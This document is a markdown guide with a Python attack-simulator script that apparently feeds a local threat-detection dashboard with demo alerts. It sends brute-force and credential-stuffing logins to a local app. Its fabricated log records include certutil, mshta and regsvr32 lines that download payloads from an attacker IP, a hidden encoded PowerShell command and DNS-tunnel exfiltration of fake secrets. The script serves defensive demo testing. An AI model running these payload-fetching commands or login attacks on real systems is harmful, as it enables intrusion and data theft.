# Attack Simulator — simulate_attacks.py
# For GitHub Copilot — Python script that generates all attack types against EduTrack
# Run this to populate ThreatSense with realistic threats for the demo

---

## What This Script Does

Hits EduTrack's own routes repeatedly to generate realistic log patterns.
Every hit on EduTrack fires a `sendLog()` call to ThreatSense.
The agents then detect the pattern and generate alerts.

Covers ALL attack types:
1. Brute force login
2. Credential stuffing
3. Port scan / network anomaly (direct logs to ThreatSense)
4. Data exfiltration (mass downloads)
5. Privilege escalation attempt
6. Off-hours access
7. Impossible travel (same user, two countries quickly)
8. Insider threat (trusted user accessing unusual data)
9. Malware / suspicious process simulation (direct logs)
10. DNS tunneling (direct logs)
11. Account takeover (brute force then success)
12. Mass data access

---

## simulate_attacks.py

```python
#!/usr/bin/env python3
"""
ThreatSense Attack Simulator — EduTrack
Generates realistic attack patterns against EduTrack to populate ThreatSense with alerts.

Usage:
  python simulate_attacks.py                          # Run all scenarios once
  python simulate_attacks.py --scenario brute_force  # Run specific scenario
  python simulate_attacks.py --loop                  # Loop forever (for live demo)
  python simulate_attacks.py --delay 5               # 5 seconds between scenarios
"""

import argparse
import time
import random
import requests
import json
from datetime import datetime, timezone
from typing import Optional

# ── Config ──────────────────────────────────────────────────────────────────
EDUTRACK_URL = "http://localhost:4000"
THREATSENSE_URL = "http://localhost:5000"
THREATSENSE_API_KEY = "ts_live_paste_your_key_here"  # ← paste your key here

# Real student credentials from seed
VALID_CREDENTIALS = [
    {"email": "alice@college.edu", "password": "password123"},
    {"email": "bob@college.edu", "password": "password123"},
    {"email": "carol@college.edu", "password": "password123"},
]

# Known attacker IPs (we'll spoof these in log payloads)
ATTACKER_IPS = [
    "185.220.101.45",   # TOR exit node — Russia
    "45.142.212.100",   # Known scanner — Ukraine
    "194.165.16.15",    # C2 server — Germany
    "103.21.244.0",     # Botnet node — China
    "91.108.4.0",       # Telegram IP range (proxy)
    "198.96.155.3",     # Anonymous proxy
]

LEGIT_IPS = [
    "192.168.1.101", "10.0.0.45", "10.0.0.67", "172.16.0.23"
]

GEO_DATA = {
    "185.220.101.45":  {"country": "Russia",  "city": "Moscow",    "lat": 55.7558, "lon": 37.6176},
    "45.142.212.100":  {"country": "Ukraine", "city": "Kyiv",      "lat": 50.4501, "lon": 30.5234},
    "194.165.16.15":   {"country": "Germany", "city": "Frankfurt", "lat": 50.1109, "lon": 8.6821},
    "103.21.244.0":    {"country": "China",   "city": "Beijing",   "lat": 39.9042, "lon": 116.4074},
    "91.108.4.0":      {"country": "Netherlands", "city": "Amsterdam", "lat": 52.3676, "lon": 4.9041},
    "198.96.155.3":    {"country": "USA",     "city": "Chicago",   "lat": 41.8781, "lon": -87.6298},
}

# ── Helper functions ─────────────────────────────────────────────────────────

def log(msg):
    """Print with timestamp."""
    print(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}")

def send_direct_log(log_type: str, payload: dict):
    """Send a log directly to ThreatSense (bypassing EduTrack — for network/process/dns attacks)."""
    try:
        r = requests.post(
            f"{THREATSENSE_URL}/api/ingest-log",
            json={"log_type": log_type, "source": "EduTrack", "payload": payload},
            headers={"x-api-key": THREATSENSE_API_KEY, "Content-Type": "application/json"},
            timeout=5
        )
        return r.status_code == 201
    except Exception as e:
        log(f"Direct log failed: {e}")
        return False

def get_auth_token(email: str, password: str) -> Optional[str]:
    """Login to EduTrack and return JWT token."""
    try:
        r = requests.post(f"{EDUTRACK_URL}/api/auth/login", json={"email": email, "password": password}, timeout=5)
        if r.status_code == 200:
            return r.json().get("token")
    except:
        pass
    return None

def call_edutrack(method: str, path: str, token: str = None, data: dict = None):
    """Make an authenticated request to EduTrack."""
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    try:
        url = f"{EDUTRACK_URL}{path}"
        if method == "GET":
            return requests.get(url, headers=headers, timeout=5)
        elif method == "POST":
            return requests.post(url, json=data or {}, headers=headers, timeout=5)
        elif method == "PATCH":
            return requests.patch(url, json=data or {}, headers=headers, timeout=5)
    except Exception as e:
        log(f"EduTrack request failed: {e}")
        return None

# ── Attack Scenarios ─────────────────────────────────────────────────────────

def scenario_brute_force():
    """
    Attack: Brute Force Login
    Pattern: 30+ failed login attempts against one account from same IP within 60 seconds
    Triggers: Auth Agent — brute_force flag
    MITRE: T1110 — Brute Force
    """
    log("🔴 SCENARIO: Brute Force Login Attack")
    target_email = "alice@college.edu"
    attacker_ip = "185.220.101.45"
    passwords = ["password", "123456", "alice123", "letmein", "qwerty", "admin",
                 "college2024", "password1", "abc123", "iloveyou", "monkey",
                 "dragon", "master", "sunshine", "princess", "shadow", "superman",
                 "michael", "football", "charlie", "donald", "654321", "777777",
                 "welcome", "hello", "whatever", "freedom", "hotdog", "baseball",
                 "solo", "starwars"]

    for i, pwd in enumerate(passwords):
        # Hit EduTrack — it will fire sendLog('auth', {status: 'failure'})
        call_edutrack("POST", "/api/auth/login", data={"email": target_email, "password": pwd})
        log(f"  Attempt {i+1}/{len(passwords)} with '{pwd}' — failed")
        time.sleep(0.3)  # ~30 attempts in 9 seconds = very fast = brute force

    log("  ✅ Brute force scenario complete — 30 failed attempts sent")


def scenario_credential_stuffing():
    """
    Attack: Credential Stuffing
    Pattern: Different username/password combos from same IP — like a leaked database
    Triggers: Auth Agent — credential_stuffing flag
    MITRE: T1110.004 — Credential Stuffing
    """
    log("🔴 SCENARIO: Credential Stuffing")
    # These are "leaked" credential pairs — none will work
    leaked_creds = [
        ("john.doe@gmail.com", "John@2023"),
        ("jane.smith@yahoo.com", "Smith#456"),
        ("user123@hotmail.com", "User!2024"),
        ("alice.wonder@outlook.com", "Alice$789"),
        ("bob.builder@gmail.com", "Builder@1"),
        ("carol.king@yahoo.com", "King&2023"),
        ("david.jones@gmail.com", "Jones#001"),
        ("emma.watson@college.edu", "Emma@2024"),
        ("frank.castle@gmail.com", "Castle!99"),
        ("grace.hopper@edu.in", "Hopper#1"),
        ("harry.potter@gmail.com", "Hogwarts1"),
        ("iris.west@yahoo.com", "West@2024"),
        ("jack.ryan@outlook.com", "Ryan!CIA1"),
        ("kate.bishop@gmail.com", "Bishop#42"),
        ("liam.neeson@hotmail.com", "Taken!123"),
    ]

    for email, pwd in leaked_creds:
        call_edutrack("POST", "/api/auth/login", data={"email": email, "password": pwd})
        log(f"  Tried: {email[:20]}... — no match")
        time.sleep(0.5)

    log("  ✅ Credential stuffing complete — 15 unique account attempts")


def scenario_account_takeover():
    """
    Attack: Account Takeover (Brute Force → Success)
    Pattern: Multiple failed attempts, then successful login — then suspicious activity
    Triggers: Auth Agent — brute_force + successful_login_after_failures
    MITRE: T1110, T1078
    """
    log("🔴 SCENARIO: Account Takeover")

    # Step 1: 10 failed attempts
    for i in range(10):
        call_edutrack("POST", "/api/auth/login", data={"email": "bob@college.edu", "password": f"wrong{i}"})
        time.sleep(0.4)

    log("  10 failed attempts done...")

    # Step 2: Successful login (the real password)
    token = get_auth_token("bob@college.edu", "password123")
    if token:
        log("  Successful login achieved!")
        # Step 3: Immediately access sensitive data (unusual post-login behavior)
        call_edutrack("GET", "/api/grades/all", token=token)
        call_edutrack("GET", "/api/admin/students", token=token)
        call_edutrack("GET", "/api/admin/logs", token=token)
        for _ in range(5):
            call_edutrack("GET", "/api/assignments/download", token=token)
            time.sleep(0.2)
        log("  ✅ Account takeover complete — brute force + privilege escalation logged")
    else:
        log("  ⚠️  Could not get token for account takeover demo")


def scenario_data_exfiltration():
    """
    Attack: Data Exfiltration
    Pattern: Login normally, then download massive amounts of data — 40x baseline
    Triggers: Behavioral Agent — data_exfiltration, baseline_deviation
    MITRE: T1041 — Exfiltration Over C2 Channel
    """
    log("🔴 SCENARIO: Data Exfiltration")
    token = get_auth_token("carol@college.edu", "password123")
    if not token:
        log("  ⚠️  Could not get token")
        return

    log("  Logged in as carol — starting mass download...")

    # Download same assignment 20 times — simulates bulk data theft
    for i in range(20):
        # Direct log with huge file size to trigger behavioral agent
        send_direct_log('behavioral', {
            "event": "material_downloaded",
            "user_id": "carol@college.edu",
            "bytes_downloaded": random.randint(50 * 1024 * 1024, 200 * 1024 * 1024),  # 50-200MB each
            "cumulative_bytes": (i + 1) * 100 * 1024 * 1024,
            "source_ip": random.choice(LEGIT_IPS),
            "status": "success",
            "session_id": "sess_carol_exfil_001",
            "baseline_bytes": 2 * 1024 * 1024,  # normal is 2MB
        })
        log(f"  Download {i+1}/20 — {random.randint(50, 200)}MB")
        time.sleep(0.2)

    log("  ✅ Data exfiltration scenario complete — 2GB+ downloaded vs 2MB baseline")


def scenario_privilege_escalation():
    """
    Attack: Privilege Escalation Attempt
    Pattern: Regular student repeatedly tries admin endpoints
    Triggers: Behavioral Agent — privilege_escalation_attempt
    MITRE: T1068 — Exploitation for Privilege Escalation
    """
    log("🔴 SCENARIO: Privilege Escalation")
    token = get_auth_token("david@college.edu", "password123")
    if not token:
        log("  ⚠️  Could not get token")
        return

    admin_endpoints = [
        "/api/admin/students",
        "/api/admin/logs",
        "/api/grades/all",
        "/api/admin/students",
        "/api/admin/logs",
    ]

    for ep in admin_endpoints:
        r = call_edutrack("GET", ep, token=token)
        status = r.status_code if r else "error"
        log(f"  Attempted {ep} → {status}")
        time.sleep(1)

    log("  ✅ Privilege escalation scenario complete — 5 unauthorized admin endpoint attempts")


def scenario_port_scan():
    """
    Attack: Network Port Scan
    Pattern: One IP scanning 200+ ports against the server — direct log to ThreatSense
    Triggers: Network Agent — port_scan, horizontal_scan
    MITRE: T1046 — Network Service Scanning
    """
    log("🔴 SCENARIO: Port Scan")
    attacker_ip = "185.220.101.45"
    geo = GEO_DATA[attacker_ip]

    common_ports = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 993, 995,
                    1433, 1521, 3306, 3389, 4444, 5432, 5900, 6379, 8080, 8443, 8888,
                    9000, 9200, 27017, 27018, 28017]

    ports_scanned = list(range(1, 100)) + common_ports
    random.shuffle(ports_scanned)

    send_direct_log('network', {
        "event": "port_scan_detected",
        "source_ip": attacker_ip,
        "dest_ip": "10.0.0.1",
        "ports_scanned": ports_scanned[:200],
        "ports_open": [80, 4000, 5000],
        "scan_duration_seconds": 12,
        "packets_per_second": 150,
        "protocol": "TCP SYN",
        "scan_type": "horizontal",
        "country": geo["country"],
        "city": geo["city"],
        "lat": geo["lat"],
        "lon": geo["lon"],
        "source_ip_reputation": "known_tor_exit_node",
        "status": "detected",
    })

    log(f"  Sent port scan log — 200 ports from {attacker_ip} ({geo['country']})")
    log("  ✅ Port scan scenario complete")


def scenario_c2_beaconing():
    """
    Attack: C2 Beaconing (malware phoning home)
    Pattern: Regular interval requests to a known C2 server — predictable timing
    Triggers: Network Agent — c2_beacon, known_bad_ip, regular_interval
    MITRE: T1071.001 — Web Protocols C2
    """
    log("🔴 SCENARIO: C2 Beaconing")
    c2_ip = "194.165.16.15"
    geo = GEO_DATA[c2_ip]

    log("  Sending 8 beacon signals at 30-second intervals (simulated)...")
    for i in range(8):
        send_direct_log('network', {
            "event": "outbound_connection",
            "source_ip": "10.0.0.45",           # internal infected host
            "dest_ip": c2_ip,
            "dest_port": 4444,
            "protocol": "HTTPS",
            "bytes_sent": random.randint(200, 400),  # small constant payload = beacon
            "bytes_received": random.randint(100, 200),
            "interval_seconds": 300,              # every 5 minutes = beaconing
            "beacon_count": i + 1,
            "jitter_ms": random.randint(0, 2000),
            "country": geo["country"],
            "city": geo["city"],
            "lat": geo["lat"],
            "lon": geo["lon"],
            "dest_ip_reputation": "known_c2_server",
            "domain": "update.totallylegit-updates.com",
            "user_agent": "Mozilla/5.0 (compatible; update-checker/1.0)",
            "status": "connection_established",
        })
        log(f"  Beacon {i+1}/8 sent to {c2_ip}:{4444}")
        time.sleep(0.5)  # Fast for demo, represents real 5-min beacons

    log("  ✅ C2 beaconing scenario complete")


def scenario_malware_process():
    """
    Attack: Malware Execution / Suspicious Process
    Pattern: Word doc spawns PowerShell with encoded command → connects to C2
    Triggers: Malware Agent — suspicious_lineage, lolbas, encoded_command
    MITRE: T1059.001, T1218, T1055
    """
    log("🔴 SCENARIO: Malware / Suspicious Process")

    # Simulate Office macro attack
    send_direct_log('process', {
        "event": "process_created",
        "process_name": "powershell.exe",
        "parent_process": "winword.exe",
        "grandparent_process": "OUTLOOK.EXE",
        "command_line": "powershell.exe -WindowStyle Hidden -EncodedCommand SGVsbG8gV29ybGQgdGhpcyBpcyBhIG1hbHdhcmUgc2ltdWxhdGlvbg==",
        "process_id": 4821,
        "parent_pid": 3204,
        "user": "EDUTRACK\\david",
        "hostname": "WS-DAVID-042",
        "source_ip": "10.0.0.42",
        "working_directory": "C:\\Users\\david\\Downloads",
        "file_hash_md5": "5d41402abc4b2a76b9719d911017c592",
        "file_hash_sha256": "2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824",
        "is_encoded": True,
        "is_hidden": True,
        "status": "executed",
    })
    log("  PowerShell spawned from Word with encoded command")
    time.sleep(1)

    # Simulate process injection
    send_direct_log('process', {
        "event": "process_injection_detected",
        "injector_process": "powershell.exe",
        "target_process": "svchost.exe",
        "technique": "process_hollowing",
        "pid": 4821,
        "target_pid": 892,
        "hostname": "WS-DAVID-042",
        "source_ip": "10.0.0.42",
        "status": "detected",
    })
    log("  Process injection into svchost.exe detected")
    time.sleep(0.5)

    # Simulate LOLBAS (Living off the Land Binaries)
    lolbas_commands = [
        {"binary": "certutil.exe", "args": "-urlcache -f http://194.165.16.15/payload.exe C:\\temp\\p.exe"},
        {"binary": "mshta.exe",    "args": "http://194.165.16.15/evil.hta"},
        {"binary": "regsvr32.exe", "args": "/s /n /u /i:http://194.165.16.15/payload.sct scrobj.dll"},
    ]

    for cmd in lolbas_commands:
        send_direct_log('process', {
            "event": "lolbas_execution",
            "process_name": cmd["binary"],
            "args": cmd["args"],
            "parent_process": "powershell.exe",
            "hostname": "WS-DAVID-042",
            "source_ip": "10.0.0.42",
            "is_lolbas": True,
            "status": "executed",
        })
        log(f"  LOLBAS: {cmd['binary']} used for payload download")
        time.sleep(0.3)

    log("  ✅ Malware/process scenario complete")


def scenario_dns_tunneling():
    """
    Attack: DNS Tunneling
    Pattern: High-entropy, very long DNS subdomains — data exfiltration over DNS
    Triggers: Network Agent — dns_tunneling, high_entropy_query
    MITRE: T1071.004 — DNS C2
    """
    log("🔴 SCENARIO: DNS Tunneling")

    import base64, hashlib

    def generate_dns_tunnel_subdomain(data: str) -> str:
        """Generate realistic high-entropy DNS tunnel subdomain."""
        encoded = base64.b64encode(data.encode()).decode().replace("=", "").replace("+", "a").replace("/", "b")
        return encoded[:60]

    c2_domain = "tunnel.evildomain-c2server.net"
    source_ip = "10.0.0.88"  # Internal infected host

    sensitive_data_chunks = [
        '{"user":"admin","pass":"admin123"}',
        '{"key":"sk-ant-api-secret-data-here"}',
        '{"db":"mongodb://admin:pass@server:27017"}',
        '{"card":"4532015112830366","cvv":"123"}',
        '{"secret_file":"/etc/passwd:root:x:0:0"}',
        '{"ssh_key":"-----BEGIN RSA PRIVATE KEY-----"}',
        '{"session_token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9"}',
    ]

    for i, chunk in enumerate(sensitive_data_chunks):
        subdomain = generate_dns_tunnel_subdomain(chunk)
        entropy = 4.1 + random.uniform(0, 0.5)  # High entropy = suspicious

        send_direct_log('dns', {
            "event": "dns_query",
            "query_type": "TXT",
            "domain": f"{subdomain}.{c2_domain}",
            "subdomain": subdomain,
            "subdomain_length": len(subdomain),
            "subdomain_entropy": round(entropy, 2),
            "source_ip": source_ip,
            "dest_dns_server": "8.8.8.8",
            "response": "NXDOMAIN",
            "is_suspicious": True,
            "tunnel_indicator": "high_entropy_subdomain",
            "query_number": i + 1,
            "status": "detected",
        })
        log(f"  Tunnel query {i+1}/7 — subdomain entropy: {entropy:.2f} (threshold: 3.5)")
        time.sleep(0.3)

    log("  ✅ DNS tunneling scenario complete")


def scenario_insider_threat():
    """
    Attack: Insider Threat
    Pattern: Legitimate user suddenly accesses data far outside their normal pattern
    Triggers: Behavioral Agent — insider_threat, unusual_access_pattern, baseline_deviation
    MITRE: T1078 — Valid Accounts
    """
    log("🔴 SCENARIO: Insider Threat")
    token = get_auth_token("alice@college.edu", "password123")
    if not token:
        log("  ⚠️  Could not get token")
        return

    # Normal access — alice's baseline is: view own grades, 1-2 downloads
    call_edutrack("GET", "/api/grades", token=token)
    time.sleep(0.5)

    # Now suddenly access WAY more than her baseline
    log("  Alice (trusted user) starting unusual data access...")
    for i in range(15):
        send_direct_log('behavioral', {
            "event": "unusual_resource_access",
            "user_id": "alice@college.edu",
            "resource_type": "grade_records",
            "records_accessed": random.randint(100, 500),
            "baseline_records": 5,
            "deviation_factor": random.randint(20, 100),
            "access_time": "03:00",  # 3 AM = off hours
            "source_ip": "192.168.1.101",  # internal IP
            "session_duration_minutes": 2,
            "is_off_hours": True,
            "user_tenure_days": 180,       # long-standing user
            "new_resource_type": True,     # accessing something never accessed before
            "status": "allowed",
        })
        time.sleep(0.2)
        log(f"  Unusual access {i+1}/15 — {random.randint(100,500)} records accessed")

    log("  ✅ Insider threat scenario complete")


def scenario_off_hours_access():
    """
    Attack: Off-Hours / Impossible Travel Access
    Pattern: User logs in at 3 AM from Russia then 2 minutes later from India
    Triggers: Auth Agent — off_hours, impossible_travel, new_country
    MITRE: T1078 — Valid Accounts
    """
    log("🔴 SCENARIO: Off-Hours Access + Impossible Travel")

    # Login from Russia at 3 AM
    send_direct_log('auth', {
        "event": "login_success",
        "user_id": "bob@college.edu",
        "status": "success",
        "source_ip": "185.220.101.45",
        "country": "Russia",
        "city": "Moscow",
        "lat": 55.7558,
        "lon": 37.6176,
        "login_time": "03:12:00",
        "is_off_hours": True,
        "new_country": True,
        "session_id": "sess_bob_russia_001",
    })
    log("  Bob logged in from Russia at 3:12 AM")
    time.sleep(2)

    # Login from India 2 minutes later — impossible to travel that fast
    send_direct_log('auth', {
        "event": "login_success",
        "user_id": "bob@college.edu",
        "status": "success",
        "source_ip": "10.0.0.45",
        "country": "India",
        "city": "Hyderabad",
        "lat": 17.3850,
        "lon": 78.4867,
        "login_time": "03:14:00",
        "is_off_hours": True,
        "new_country": False,
        "time_since_last_login_minutes": 2,
        "distance_from_last_login_km": 6400,  # Moscow to Hyderabad
        "impossible_travel": True,
        "session_id": "sess_bob_india_001",
    })
    log("  Bob logged in from India at 3:14 AM — 6400km travel in 2 minutes!")
    log("  ✅ Impossible travel scenario complete")


def scenario_coordinated_attack():
    """
    Master scenario: Coordinated multi-vector attack
    Combines port scan → brute force → account takeover → data exfiltration
    This generates CRITICAL alerts.
    """
    log("🔴🔴 SCENARIO: COORDINATED ATTACK (all vectors)")
    log("  This will generate CRITICAL alerts on ThreatSense")
    log("")

    log("[1/5] Reconnaissance — port scan")
    scenario_port_scan()
    time.sleep(2)

    log("[2/5] Initial access — brute force")
    scenario_brute_force()
    time.sleep(2)

    log("[3/5] Account takeover")
    scenario_account_takeover()
    time.sleep(2)

    log("[4/5] Payload delivery — malware")
    scenario_malware_process()
    time.sleep(2)

    log("[5/5] Exfiltration — data theft + DNS tunnel")
    scenario_data_exfiltration()
    time.sleep(1)
    scenario_dns_tunneling()

    log("")
    log("✅✅ COORDINATED ATTACK COMPLETE — Check ThreatSense dashboard for CRITICAL alerts")


# ── Scenario Registry ──────────────────────────────────────────────────────

SCENARIOS = {
    "brute_force":          scenario_brute_force,
    "credential_stuffing":  scenario_credential_stuffing,
    "account_takeover":     scenario_account_takeover,
    "data_exfiltration":    scenario_data_exfiltration,
    "privilege_escalation": scenario_privilege_escalation,
    "port_scan":            scenario_port_scan,
    "c2_beaconing":         scenario_c2_beaconing,
    "malware_process":      scenario_malware_process,
    "dns_tunneling":        scenario_dns_tunneling,
    "insider_threat":       scenario_insider_threat,
    "off_hours_access":     scenario_off_hours_access,
    "coordinated_attack":   scenario_coordinated_attack,
}

# ── Main ─────────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(description="ThreatSense Attack Simulator")
    parser.add_argument("--scenario", type=str, help=f"Specific scenario to run. Options: {', '.join(SCENARIOS.keys())}")
    parser.add_argument("--loop", action="store_true", help="Loop all scenarios continuously")
    parser.add_argument("--delay", type=int, default=5, help="Seconds between scenarios (default: 5)")
    args = parser.parse_args()

    print("=" * 60)
    print("  ThreatSense Attack Simulator — EduTrack")
    print(f"  EduTrack URL: {EDUTRACK_URL}")
    print(f"  ThreatSense URL: {THREATSENSE_URL}")
    print("=" * 60)
    print()

    # Check EduTrack is reachable
    try:
        r = requests.get(f"{EDUTRACK_URL}/health", timeout=3)
        print(f"✅ EduTrack is reachable (status: {r.status_code})")
    except:
        print("⚠️  WARNING: EduTrack is not reachable at", EDUTRACK_URL)
        print("   Some scenarios will still work (direct ThreatSense logs)")

    # Check ThreatSense is reachable
    try:
        r = requests.get(f"{THREATSENSE_URL}/health", timeout=3)
        print(f"✅ ThreatSense is reachable (status: {r.status_code})")
    except:
        print("❌ ERROR: ThreatSense is not reachable at", THREATSENSE_URL)
        print("   Start ThreatSense backend first!")
        return

    print()

    if args.scenario:
        if args.scenario not in SCENARIOS:
            print(f"Unknown scenario: {args.scenario}")
            print(f"Available: {', '.join(SCENARIOS.keys())}")
            return
        SCENARIOS[args.scenario]()
    elif args.loop:
        while True:
            for name, fn in SCENARIOS.items():
                if name == "coordinated_attack":
                    continue  # Skip in loop — too noisy
                log(f"Running: {name}")
                fn()
                time.sleep(args.delay)
    else:
        # Run all scenarios once (except coordinated — that combines all)
        standalone = [k for k in SCENARIOS if k != "coordinated_attack"]
        for name in standalone:
            log(f"Running: {name}")
            SCENARIOS[name]()
            time.sleep(args.delay)
        print()
        print("=" * 60)
        print("  All scenarios complete! Check ThreatSense dashboard.")
        print("=" * 60)


if __name__ == "__main__":
    main()
```

---

## How to Run

```bash
# Install dependencies (one time)
pip install requests

# Edit the API key at the top of the script
# THREATSENSE_API_KEY = "ts_live_paste_your_key_here"

# Run all scenarios
python simulate_attacks.py

# Run specific scenario
python simulate_attacks.py --scenario brute_force
python simulate_attacks.py --scenario coordinated_attack
python simulate_attacks.py --scenario dns_tunneling
python simulate_attacks.py --scenario malware_process

# Loop forever (for live demo)
python simulate_attacks.py --loop --delay 10

# Run coordinated attack (CRITICAL alerts)
python simulate_attacks.py --scenario coordinated_attack
```

## Demo Order (for best presentation)

```bash
# 1. Start with normal traffic to show baseline
python simulate_attacks.py --scenario off_hours_access

# 2. Show brute force — explain Auth Agent detecting it
python simulate_attacks.py --scenario brute_force

# 3. Show network attack — explain Network Agent
python simulate_attacks.py --scenario port_scan

# 4. Big finale — all vectors at once = CRITICAL alert
python simulate_attacks.py --scenario coordinated_attack
```
